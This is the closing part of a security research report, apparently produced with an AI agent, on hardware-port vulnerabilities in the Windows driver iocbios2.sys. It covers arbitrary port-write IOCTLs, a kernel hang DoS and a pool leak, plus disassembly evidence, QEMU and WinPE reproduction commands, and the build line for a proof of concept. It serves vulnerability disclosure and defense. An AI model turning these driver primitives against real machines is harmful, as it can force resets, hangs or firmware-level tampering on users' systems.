- Fix the `ExceptionCode == 1` filters and add a timeout to `KeWaitForSingleObject` to avoid hang DoS.
- Monitor for suspicious `out` to 0xCF9/0x64/0xB2/PM1_CNT from iocbios2.sys with ETW/telemetry; SMM/SPI events.

---

## 6. New bugs / corrections discovered (with evidence)

1. **0x2484 is not a port read; driver has zero IN instructions.** Only three `out %al,(%dx)` (0x14000101a, 0x140001041, 0x140001091). The `0x2484` "read command" returns `{command_dword, 0}` / `Information=OutputBufferLength` only. Evidence: objdump + Unicorn hook (`emulator_port_proof.txt`) + disasm notes. This corrects the existing report wording "0x2484/0x2488 I/O port read/write path".
2. **Secondary arbitrary byte-OUT via `0x2018`/`0x201C`** (new). Request byte `+4` is zero-extended to a 16-bit port (8-bit port) and byte `+5` is the value; the OUT executes in `IocWritePortForPhysicalReadDpc`/`WriteDpc` regardless of the physical read/write. Evidence: disasm 0x140002786..0x14000279a, 0x140003030/0x1400030c0; emulator proof.
3. **`0x2484` returns NTSTATUS `0x80010001` if the command dword equals `0x80010001`, after still issuing the OUT with value 0x01 and returning `Information=0` with no output copy.** Evidence: Unicorn (`status=80010001 info=0 outs=[(0xE9,1,0x01)]`). Minor status-spoof/echo quirk.
4. **`0x2488` EchoData dword at `buf+0xB` is dead** (passed to helper and stored in pool+0x10, never copied back/out). Evidence: disasm/decompile.
5. **DPC has an unlimited wait and no port validation**: `KeWaitForSingleObject(..., Timeout=NULL)`; a port write causing SMI/SMM livelock/reset-without-transition hangs the calling thread in kernel forever. Combined with SMI port 0xB2 or TCO, a local DoS primitive.
6. **Writes are at DISPATCH_LEVEL on the BSP with IF=0** and the driver toggles CR8 around queueing; ensures system-wide effect but preempts the BSP only. Not a bug per se, important for exploit reliability (interleaving only from other CPUs/OS between IOCTLs).
7. **Output buffer overwrite semantics**: `0x2484` overwrites SystemBuffer[0..7] (destroying the port field at +4..5) with `[cmd_dword][0]`; `0x2488` overwrites [0..3] with command dword. Information=OutputBufferLength in both; tail beyond initialized bytes leaks stale pool (existing finding, confirmed exactly: for outlen 0x40 and inlen 23, bytes 23..0x3F are 0xCC in emulator, Information=0x40).
8. **`0x2484` requires 23-byte InputBufferLength but only uses bytes +4..+9 (+ unused +0xA,+0xF,+0x13)**; the unused dwords at +0xF/+0x13 are copied into pool (no impact but increases required input length).
9. **QEMU fidelity caveats relevant to testers**: QEMU i440FX ignores byte writes to CF8 and fw_cfg selector 0x510, ignores port-0x92 INIT bit, and uses PMBASE 0x600 (not typical Intel 0x400); do not conclude a primitive fails on real hardware based on these QEMU tests.

(Already-known issues confirmed while analyzing: `SeAuditPrivilege || SeSystemEnvironmentPrivilege` gate; uninitialized pool tail in 0x2484/0x2488; exception filters compare code to 1; weak device DACL.)

---

## 7. Reproduction commands

### 7.1 Emulator proof
```sh
cd weaponization/ioport-weaponize
/Users/int/.prime/agent/kernel-venv/bin/python run_port_emulator_proof.py | tee emulator_port_proof.txt
```
`ioc_emu_port.py` expects `../target/iocbios2.sys` absolute path (fixed in copy) and adds `UC_HOOK_INSN UC_X86_INS_OUT`.

### 7.2 QEMU bare-metal tests
Examples (all artifacts in `qemu_baremetal/`):
```sh
nasm -f bin -o ports.bin ports.asm
qemu-system-x86_64 -accel tcg -m 64 -machine pc \
  -drive file=ports.bin,format=raw,if=ide,index=0 -boot c \
  -display none -monitor none -debugcon file:dbg.log \
  -trace enable=pci_cfg_write -trace enable=mc146818_rtc_ioport_write \
  -trace enable=fw_cfg_select -trace enable=pic_ioport_write 2> trace.log
# CF9 reset (with -no-reboot; QEMU exits in ~0.2s, debugcon 'A' only)
qemu-system-x86_64 -accel tcg -m 64 -machine pc -no-reboot \
  -drive file=cf9a.bin,format=raw,if=ide,index=0 -boot c \
  -display none -monitor none -debugcon file:cf9a.dbg
# ACPI S5 (no -no-reboot; QEMU exits 0 in ~0.25s): acpi_b600.bin
```
`qemu_baremetal_results.txt` lists all test outcomes and asm mapping.

### 7.3 WinPE full driver run
Prepared `porttest.exe` (static mingw build), `startnet_port.cmd`, and ISO `work/porttest.iso` (based on the package's WinPE WIM with `startnet` replaced and `/ioc/porttest.exe` added; original `boot/winpe_x64_havoc.iso` untouched). Reproduce:
```sh
cd weaponization/ioport-weaponize/work
cp ../../../../../../boot/iocdata_base.raw run.raw    # adjust relative path to package's boot/iocdata_base.raw
timeout 900 qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=run.raw,format=raw,if=ide,index=0 -cdrom porttest.iso -boot d \
  -display none -monitor none -no-reboot -net none \
  -debugcon file:port_dbg.log \
  -trace enable=pci_cfg_write -trace enable=mc146818_rtc_ioport_write \
  -trace enable=fw_cfg_select -trace enable=apm_io_write \
  -trace enable=pckbd_kbd_write_command 2> port_trace.log
```
Results on data disk: `PORTTEST.TXT` (exe output), `PORTCMD.TXT`/`PORTCMD2.TXT` (cmd redirection), debugcon `port_dbg.log`, QEMU trace `port_trace.log`. To select ACPI S5 terminal action instead of CF9 reset, create `ACPI.TXT` on the FAT disk root.

### 7.4 PoC source
`porttest.c` is the full Windows x64 PoC (driver install + all wire/target tests + terminal action); `porttest.exe` compiled with:
```sh
x86_64-w64-mingw32-gcc -O2 -static -o porttest.exe porttest.c -ladvapi32
```

---

## 8. File inventory
| File | Contents |
|---|---|
| `findings.md` | this report |
| `emulator_port_proof.txt` | Unicorn proof output (all assertions passed) |
| `run_port_emulator_proof.py`, `ioc_emu_port.py` | emulator harness + proof script |
| `port_disasm_notes.txt` | exact disassembly addresses/instructions for every claim |
| `porttest.c`, `porttest.exe`, `startnet_port.cmd` | Windows PoC and WinPE script |
| `qemu_baremetal/qemu_baremetal_results.txt` | QEMU 11.1.2 bare-metal behavior summary |
| `qemu_baremetal/*.asm`, `*.dbg`, `*.trace` | test sources and QEMU traces/logs (`ports.*`, `pci3`, `pciread`, `smram`, `cf9a`, `kbc`, `acpi_b600`, `acpi_w600`, `smi92`, `fw`) |
| `work/` | build artifacts: `porttest.iso`, `boot_port.wim`, `run2.raw`, `port_dbg2.log`, `port_trace2.log`, raw test sector binaries |
